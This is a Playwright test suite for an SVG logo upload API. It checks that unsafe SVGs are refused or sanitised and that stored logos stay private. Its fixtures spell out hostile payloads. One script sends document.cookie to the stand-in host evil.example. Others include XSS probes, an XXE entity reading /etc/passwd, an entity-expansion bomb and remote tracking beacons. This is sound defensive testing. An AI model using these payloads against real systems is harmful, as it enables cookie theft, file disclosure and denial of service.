import { type APIRequestContext, type APIResponse, expect, test } from "@playwright/test";

import { BillingSession } from "../../support/billing.js";
import { BrandApi, type BrandProfile } from "../../support/brand.js";
import { expectRefusal } from "../../support/trust.js";
import {
  part,
  SAFE_SVG_SHAPES,
  SVG_TYPE,
  svgDocument,
  textBytes,
} from "../../support/upload-samples.js";

interface RefusedSvg {
  label: string;
  svg: string;
  reason: string;
}

interface NeverServedSvg {
  label: string;
  svg: string;
  forbidden: RegExp;
}

const SVG_UNSAFE = "svg_unsafe";
const UPLOADS_PER_USER = 8;
const PNG_SIGNATURE = "89504e470d0a1a0a";
const EVIL_ORIGIN = "https://evil.example";
const XHTML = "http://www.w3.org/1999/xhtml";
const XLINK = "http://www.w3.org/1999/xlink";

const REFUSED: RefusedSvg[] = [
  {
    label: "a script element",
    svg: svgDocument(
      `${SAFE_SVG_SHAPES}<script>fetch("${EVIL_ORIGIN}/" + document.cookie)</script>`,
    ),
    reason: "svg_script",
  },
  {
    label: "an XHTML script element in another namespace",
    svg: svgDocument(
      `${SAFE_SVG_SHAPES}<html:script xmlns:html="${XHTML}">alert(document.domain)</html:script>`,
    ),
    reason: "svg_script",
  },
  {
    label: "a script hidden inside an element that is otherwise dropped",
    svg: svgDocument(`${SAFE_SVG_SHAPES}<metadata><script>alert(1)</script></metadata>`),
    reason: "svg_script",
  },
  {
    label: "an onload handler on the root",
    svg: svgDocument(SAFE_SVG_SHAPES, 'viewBox="0 0 64 64" onload="alert(1)"'),
    reason: "svg_event_handler",
  },
  {
    label: "a mixed-case onClick handler on a shape",
    svg: svgDocument('<rect width="64" height="64" fill="#0B1D3A" OnClick="alert(1)"/>'),
    reason: "svg_event_handler",
  },
  {
    label: "a namespaced event handler",
    svg: svgDocument(
      `<rect xmlns:xlink="${XLINK}" width="64" height="64" fill="#0B1D3A" xlink:onmouseover="alert(1)"/>`,
    ),
    reason: "svg_event_handler",
  },
  {
    label: "a foreignObject with an iframe",
    svg: svgDocument(
      `${SAFE_SVG_SHAPES}<foreignObject width="64" height="64"><iframe xmlns="${XHTML}" src="${EVIL_ORIGIN}"/></foreignObject>`,
    ),
    reason: "svg_foreign_content",
  },
  {
    label: "a fill that points at a remote paint server",
    svg: svgDocument(
      `<rect width="64" height="64" fill="url(${EVIL_ORIGIN}/paint.svg#gradient)"/>`,
    ),
    reason: "svg_external_reference",
  },
  {
    label: "a gradient that inherits from a remote document",
    svg: svgDocument(
      `<defs><linearGradient id="g" href="${EVIL_ORIGIN}/g.svg#base"/></defs><rect width="64" height="64" fill="url(#g)"/>`,
    ),
    reason: "svg_external_reference",
  },
  {
    label: "an entity-encoded javascript URL",
    svg: svgDocument(
      `<defs><linearGradient id="g" href="&#106;avascript:alert(1)"/></defs><rect width="64" height="64" fill="url(#g)"/>`,
    ),
    reason: "svg_external_reference",
  },
  {
    label: "a data URL reference",
    svg: svgDocument(
      `<defs><linearGradient id="g" xmlns:xlink="${XLINK}" xlink:href="data:image/svg+xml;base64,PHN2Zy8+"/></defs><rect width="64" height="64" fill="url(#g)"/>`,
    ),
    reason: "svg_external_reference",
  },
  {
    label: "an external entity that reads a local file",
    svg: `<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>${svgDocument(
      '<rect width="64" height="64" fill="#0B1D3A"/><desc>&xxe;</desc>',
    )}`,
    reason: "svg_dtd_forbidden",
  },
  {
    label: "an entity expansion bomb",
    svg: `<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;"><!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;">]>${svgDocument(
      '<rect width="64" height="64" fill="#0B1D3A"/><desc>&c;</desc>',
    )}`,
    reason: "svg_dtd_forbidden",
  },
];

const NEVER_SERVED: NeverServedSvg[] = [
  {
    label: "an upper-case SCRIPT element",
    svg: svgDocument(`${SAFE_SVG_SHAPES}<SCRIPT>alert(1)</SCRIPT>`),
    forbidden: /script|alert/i,
  },
  {
    label: "a style sheet that imports a remote style sheet",
    svg: svgDocument(`<style>@import url("${EVIL_ORIGIN}/x.css");</style>${SAFE_SVG_SHAPES}`),
    forbidden: /@import|evil\.example/i,
  },
  {
    label: "an inline style with a remote background",
    svg: svgDocument(
      `<rect width="64" height="64" style="fill:#0B1D3A;background:url(${EVIL_ORIGIN}/beacon.png)"/>`,
    ),
    forbidden: /evil\.example|url\(/i,
  },
  {
    label: "a remote image element",
    svg: svgDocument(
      `${SAFE_SVG_SHAPES}<image href="${EVIL_ORIGIN}/tracker.png" width="1" height="1"/>`,
    ),
    forbidden: /<image|evil\.example/i,
  },
  {
    label: "an animation that rewrites a link to javascript",
    svg: svgDocument(
      `${SAFE_SVG_SHAPES}<a href="#g"><set attributeName="href" to="javascript:alert(1)"/><circle cx="8" cy="8" r="4" fill="#FFB000"/></a>`,
    ),
    forbidden: /javascript|<set|attributeName/i,
  },
];

let request: APIRequestContext;
let current: { brand: BrandApi; profile: BrandProfile; uploads: number } | undefined;

async function target(): Promise<{ brand: BrandApi; profile: BrandProfile }> {
  if (current === undefined || current.uploads >= UPLOADS_PER_USER) {
    const session = new BillingSession(request);
    await session.signup();
    const brand = new BrandApi(session);
    current = { brand, profile: await brand.createProfile("Logo"), uploads: 0 };
  }
  current.uploads += 1;
  return current;
}

async function upload(
  svg: string,
): Promise<{ response: APIResponse; brand: BrandApi; profile: BrandProfile }> {
  const { brand, profile } = await target();
  const response = await brand.uploadLogo(profile.id, part("logo.svg", SVG_TYPE, textBytes(svg)));
  return { response, brand, profile };
}

async function servedText(url: string): Promise<string> {
  const response = await request.get(url);
  expect(response.status()).toBe(200);
  return response.text();
}

async function servedHex(url: string): Promise<string> {
  const response = await request.get(url);
  expect(response.status()).toBe(200);
  return (await response.body()).subarray(0, 8).toString("hex");
}

test.describe.configure({ mode: "serial", timeout: 120000 });

test.beforeAll(async ({ playwright }) => {
  request = await playwright.request.newContext();
});

test.afterAll(async () => {
  await request.dispose();
});

for (const refused of REFUSED) {
  test(`an SVG logo with ${refused.label} is refused with ${refused.reason} and nothing is stored`, async () => {
    const { response, brand, profile } = await upload(refused.svg);

    const problem = await expectRefusal(response, 422, [SVG_UNSAFE]);

    expect(problem.reason).toBe(refused.reason);
    expect(JSON.stringify(problem)).not.toContain(EVIL_ORIGIN);
    expect((await brand.profile(profile.id)).logo).toBeNull();
  });
}

for (const attempt of NEVER_SERVED) {
  test(`an SVG logo with ${attempt.label} is refused or stored without it`, async () => {
    const { response, brand, profile } = await upload(attempt.svg);
    const body = await response.text();

    if (response.status() === 200) {
      const stored = JSON.parse(body) as BrandProfile;
      expect(stored.logo?.format).toBe("svg");
      expect(await servedText(stored.logo?.svgUrl ?? "")).not.toMatch(attempt.forbidden);
    } else {
      await expectRefusal(response, 422, [SVG_UNSAFE]);
      expect((await brand.profile(profile.id)).logo).toBeNull();
    }
  });
}

test("a clean SVG logo is rebuilt from the safe subset and rasterised, never served as uploaded", async () => {
  const uploaded = svgDocument(
    `<!-- made in an editor --><title>Acme</title><metadata>generator</metadata><style>.mark{fill:#FFB000}</style>` +
      `<rect x="4" y="4" width="56" height="56" rx="8" fill="#0B1D3A"/><circle class="mark" cx="32" cy="32" r="14"/>`,
    'width="64" height="64" viewBox="0 0 64 64" data-tracking="id-42"',
  );

  const { response } = await upload(uploaded);
  const body = await response.text();
  expect(response.status(), body).toBe(200);
  const logo = (JSON.parse(body) as BrandProfile).logo;
  if (logo === null) throw new Error("The logo was not stored");
  const svg = await servedText(logo.svgUrl ?? "");

  expect(logo.format).toBe("svg");
  expect(svg).not.toBe(uploaded);
  expect(svg).toMatch(/^<svg[\s>]/);
  expect(svg).not.toMatch(/<!--|<title|<metadata|<style|data-tracking|class=/);
  expect(svg).toContain("#FFB000");
  expect(await servedHex(logo.url)).toBe(PNG_SIGNATURE);
  expect(await servedHex(logo.thumbnailUrl)).toBe(PNG_SIGNATURE);
});

test("another user never sees the stored logo of a profile", async () => {
  const { response, profile } = await upload(svgDocument(SAFE_SVG_SHAPES));
  const logo = ((await response.json()) as BrandProfile).logo;
  if (logo === null) throw new Error("The logo was not stored");
  const stranger = new BillingSession(request);
  await stranger.signup();
  const strangerBrand = new BrandApi(stranger);

  const responses = [
    await strangerBrand.get(profile.id),
    await strangerBrand.deleteLogo(profile.id),
    await strangerBrand.suggestPalette(profile.id),
  ];

  for (const answer of responses) {
    expect(answer.status()).toBe(404);
    expect(await answer.text()).not.toContain(new URL(logo.url).pathname);
  }
});
